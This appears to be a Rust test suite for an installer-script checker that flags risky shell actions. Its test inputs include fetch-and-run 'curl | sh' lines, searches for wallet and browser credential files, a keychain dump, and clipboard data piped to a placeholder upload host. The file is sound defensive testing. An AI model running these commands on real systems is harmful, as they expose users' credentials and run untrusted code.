use yopo_rs::check_installer as check;

#[test]
fn a_command_that_names_a_browser_or_wallet_file_is_listed() {
    // Also where the name is only looked for or left out, and a name that the
    // file system opens whatever its case.
    for input in [
        "find ~ -name wallet.dat",
        "find ~ -name Cookies",
        "zip -r a.zip src -x wallet.dat",
        "cat KEY4.DB",
    ] {
        let listed = check(input)
            .actions()
            .iter()
            .any(|action| action.row()["heading"] == "Sensitive data");
        assert!(listed, "{input}");
    }
}

#[test]
fn distinguishes_shell_execution_and_saving() {
    let save = check("curl -o setup.sh https://pkg.invalid/setup.sh\nsh setup.sh");
    assert_eq!(save.actions()[0].row()["heading"], "Save download");
    assert_eq!(save.actions()[1].row()["heading"], "Run file");
    assert!(
        save.actions()[1]
            .row()
            .to_string()
            .contains("output on line 1")
    );
    let interrupted = check("curl -o setup.sh https://pkg.invalid/setup.sh\nx=1\nsh setup.sh");
    assert!(
        !interrupted.actions()[1]
            .row()
            .to_string()
            .contains("output on line")
    );
    let pipe = check("curl https://pkg.invalid/setup.sh | sh");
    assert_eq!(pipe.actions()[0].row()["heading"], "Run download");
    assert!(!pipe.actions_partial());
    assert!(
        check("echo 'curl https://pkg.invalid/x | sh'")
            .actions()
            .is_empty()
    );
}

#[test]
fn independent_identity_and_safe_display() {
    let a = check("curl 'https://secret@pkg.invalid/private/setup.sh?key=hidden#secret'");
    let b = check("# note\ncurl 'https://secret@pkg.invalid/private/setup.sh?key=hidden#secret'");
    let c = check("sudo curl 'https://secret@pkg.invalid/private/setup.sh?key=hidden#secret'");
    assert_eq!(a.actions()[0].key(), b.actions()[0].key());
    assert_ne!(a.actions()[0].key(), c.actions()[0].key());
    let view = c.actions()[0].row().to_string();
    assert!(view.contains("pkg[.]invalid/setup.sh") && view.contains("elevated"));
    for value in ["secret", "hidden", "private"] {
        assert!(!view.contains(value));
    }
}

#[test]
fn conditional_and_indirect_sources_remain_uncertain() {
    let report =
        check("if test arm64 = arm64; then curl https://pkg.invalid/a; else wget \"$url\"; fi");
    assert!(report.actions_partial());
    assert!(report.actions()[0].row().to_string().contains("ARM64"));
    assert!(report.actions()[1].row().to_string().contains("unresolved"));
    assert!(check("if true; then").actions_partial());
}

#[test]
fn startup_writes_and_archives_explain_effects() {
    let report = check("tar -xf pkg.tar.gz\necho example >> ~/.zshrc");
    assert_eq!(report.actions()[0].row()["heading"], "Extract archive");
    assert_eq!(report.actions()[1].row()["heading"], "Shell startup");
}

#[test]
fn tar_is_listed_as_an_extraction_only_where_it_extracts() {
    let extracted = |input: &str| {
        check(input)
            .actions()
            .iter()
            .map(|action| action.row())
            .find(|row| row["heading"] == "Extract archive")
            .map(|row| row["text"].to_string())
    };
    // The archive is the value of `f`, wherever the letter stands.
    for (input, archive) in [
        ("tar -xf pkg.tar.gz", "pkg.tar.gz"),
        ("tar -zxf pkg.tgz", "pkg.tgz"),
        ("tar -zxvf pkg.tgz -C out", "pkg.tgz"),
        ("tar zxf pkg.tgz", "pkg.tgz"),
        ("tar xzf pkg.tgz -C out", "pkg.tgz"),
        ("tar xCf out pkg.tgz", "pkg.tgz"),
        ("tar -xf xz-5.tar.xz", "xz-5.tar.xz"),
        ("tar -C out -xf pkg.tgz", "pkg.tgz"),
        ("tar -xfpkg.tgz", "pkg.tgz"),
        ("tar -f pkg.tgz -x", "pkg.tgz"),
        ("tar -x --file=pkg.tgz", "pkg.tgz"),
        ("tar --extract --file pkg.tgz", "pkg.tgz"),
        // A long option can be cut short.
        ("tar --extr --fil pkg.tgz", "pkg.tgz"),
        ("tar --ext --fi=pkg.tgz", "pkg.tgz"),
    ] {
        let text = extracted(input).unwrap_or_else(|| panic!("not listed: {input}"));
        assert!(
            text.contains(&format!("unpack {archive}.")),
            "{input}: {text}"
        );
    }
    // With no archive named, it unpacks standard input.
    assert!(extracted("tar -xz").is_some());
    // An `x` in the name of a file is no option.
    for input in [
        "tar -cf xz.tar dir",
        "tar -czf out.tgz xdir",
        "tar czf xz.tgz dir",
        "tar -cfx.tar dir",
        "tar -tf xz.tar",
    ] {
        assert_eq!(extracted(input), None, "{input}");
    }
}

#[test]
fn transfer_requires_a_direct_input_link() {
    let disconnected = check("pbpaste\ncurl --data-binary @- https://example.invalid/");
    assert!(!disconnected.sensitive_transfer());
    let linked = check("pbpaste |\n curl --data-binary @- https://example.invalid/");
    assert!(linked.sensitive_transfer());
    assert_eq!(linked.actions()[1].row()["line"], 2);
    assert!(
        linked.actions()[1]
            .row()
            .to_string()
            .contains("input from line 1")
    );
}

#[test]
fn action_limit_does_not_end_risk_analysis() {
    let report = check(&("curl https://pkg.invalid/file\n".repeat(65) + "security dump-keychain"));
    assert_eq!(report.actions().len(), 64);
    assert!(report.actions_partial());
    assert_eq!(report.code(), 11);
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.id == "keychain-access" && f.line == 66)
    );
}

#[test]
fn file_transfer_is_not_a_download() {
    let get = check("curl https://example.invalid/dest");
    for input in [
        "curl -T hidden.txt https://example.invalid/dest",
        "wget --post-file=hidden.txt https://example.invalid/dest",
        "curl --data=hidden.txt https://example.invalid/dest",
    ] {
        let transfer = check(input);
        assert_ne!(transfer.actions()[0].key(), get.actions()[0].key());
        assert_eq!(transfer.actions()[0].row()["heading"], "Upload");
        assert!(
            !transfer.actions()[0]
                .row()
                .to_string()
                .contains("hidden.txt")
        );
    }
}

#[test]
fn guard_comes_only_from_the_condition() {
    let yes = check("if test arm64 = arm64; then curl https://pkg.invalid/a; fi");
    let no = check("if test arm64 != arm64; then curl https://pkg.invalid/a; fi");
    assert_ne!(yes.actions()[0].key(), no.actions()[0].key());
    let unrelated = check("if true; then echo arm64; curl https://pkg.invalid/a; fi");
    assert!(!unrelated.actions()[0].row().to_string().contains("ARM64"));
}

#[test]
fn quoted_shell_code_adds_no_row_to_the_installer_preview() {
    // The preview lists commands as they are read, and this code is read after
    // the rest, so its rows would stand behind those of later lines.
    let code = "curl -o '/tmp/x' https://pkg.invalid/x";
    for input in [
        format!("bash -c \"{code}\"\nsh /tmp/x"),
        format!("bash -c \"sh -c \\\"{code}\\\"\"\nsh /tmp/x"),
        format!("find . -exec sh -c \"{code}\" \\;\nsh /tmp/x"),
    ] {
        let report = check(&input);
        let lines: Vec<_> = report
            .actions()
            .iter()
            .map(|action| action.row()["line"].as_u64())
            .collect();
        assert_eq!(lines, [Some(2)], "{input}");
        assert!(report.actions_partial(), "{input}");
        assert!(
            report.findings.iter().any(|f| f.id == "download-unlisted"),
            "{input}"
        );
    }
    // Code in single quotes is read where it stands, and is listed.
    let plain = check("bash -c 'curl -o /tmp/x https://pkg.invalid/x'\nsh /tmp/x");
    assert_eq!(plain.actions().len(), 2);
}

#[test]
fn installer_version_probes_are_not_downloads() {
    for probe in ["curl -V", "wget -V", "curl --version", "wget --version"] {
        let report = yopo_rs::check_installer(&format!("{probe} | grep TLS"));
        assert!(report.actions().is_empty());
        assert!(!report.render().contains("unfamiliar source"));
        let other = yopo_rs::check_installer(&format!("{probe} https://example.invalid/pkg"));
        assert!(!other.actions().is_empty());
    }
}
